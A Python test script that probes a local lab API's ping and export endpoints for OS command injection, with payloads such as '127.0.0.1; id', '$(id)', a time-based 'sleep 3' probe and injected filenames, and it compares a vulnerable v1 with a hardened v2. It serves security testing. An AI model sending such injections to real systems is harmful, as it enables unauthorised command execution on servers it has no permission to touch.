#!/usr/bin/env python3
"""OS command injection tester for the FitTrack lab API (local only).

Targets two endpoints that shell out:
  * POST /devices/ping  - "connectivity check" built with shell=True
  * POST /export        - "export" that interpolates a filename into a shell

Detection is both output-based (command output appears in the response) and
time-based (a `sleep` injection measurably delays the response).
"""
from common import base_url, load_lines, print_row, save_evidence, send

MARKERS = ["uid=", "gid=", "root:", "Linux", "/bin"]


def looks_injected(body):
    s = str(body)
    return any(m in s for m in MARKERS)


def test_ping(base, results):
    print("\n[CMDi #1] Shell metacharacters  POST /devices/ping")
    payloads = ["127.0.0.1", "127.0.0.1; id", "127.0.0.1 && whoami",
                "127.0.0.1 | uname -a", "$(id)"]
    for payload in payloads:
        for ver in ("v1", "v2"):
            status, body, el = send("POST", f"{base}/api/{ver}/devices/ping",
                                    json={"host": payload})
            injected = ver == "v1" and looks_injected(body)
            verdict = "VULN" if injected else \
                      ("BLOCKED" if ver == "v2" else "safe")
            print_row(verdict, f"{ver} host={payload!r}", status, body, el)
            results.append({"test": "ping", "version": ver, "payload": payload,
                            "status": status, "command_executed": bool(injected),
                            "response": body})


def test_ping_timing(base, results):
    print("\n[CMDi #2] Time-based blind  (sleep 3 injection, v1)")
    status, body, el = send("POST", f"{base}/api/v1/devices/ping",
                            json={"host": "127.0.0.1; sleep 3"})
    delayed = el is not None and el >= 3
    print_row("VULN" if delayed else "safe",
              f"v1 sleep-3 -> elapsed {el}s", status, {"elapsed": el}, el)
    results.append({"test": "ping_timing", "elapsed_s": el,
                    "time_based_confirmed": bool(delayed)})


def test_export(base, results):
    print("\n[CMDi #3] Filename injection  POST /export")
    payloads = ["export.csv", "x.csv; id #", "x.csv && ls /tmp #", "$(whoami).csv"]
    for payload in payloads:
        for ver in ("v1", "v2"):
            status, body, el = send("POST", f"{base}/api/{ver}/export",
                                    json={"filename": payload})
            injected = ver == "v1" and looks_injected(body)
            verdict = "VULN" if injected else \
                      ("BLOCKED" if (ver == "v2" and status == 400) else
                       ("safe" if ver == "v2" else "noexec"))
            print_row(verdict, f"{ver} filename={payload!r}", status, body, el)
            results.append({"test": "export", "version": ver, "payload": payload,
                            "status": status, "command_executed": bool(injected),
                            "response": body})


def main():
    base = base_url()
    print(f"=== OS Command Injection test suite against {base} ===")
    print(f"    payload reference: payloads/cmdi.txt ({len(load_lines('cmdi.txt'))} payloads)")
    results = []
    test_ping(base, results)
    test_ping_timing(base, results)
    test_export(base, results)
    save_evidence("cmdi_results", results)


if __name__ == "__main__":
    main()
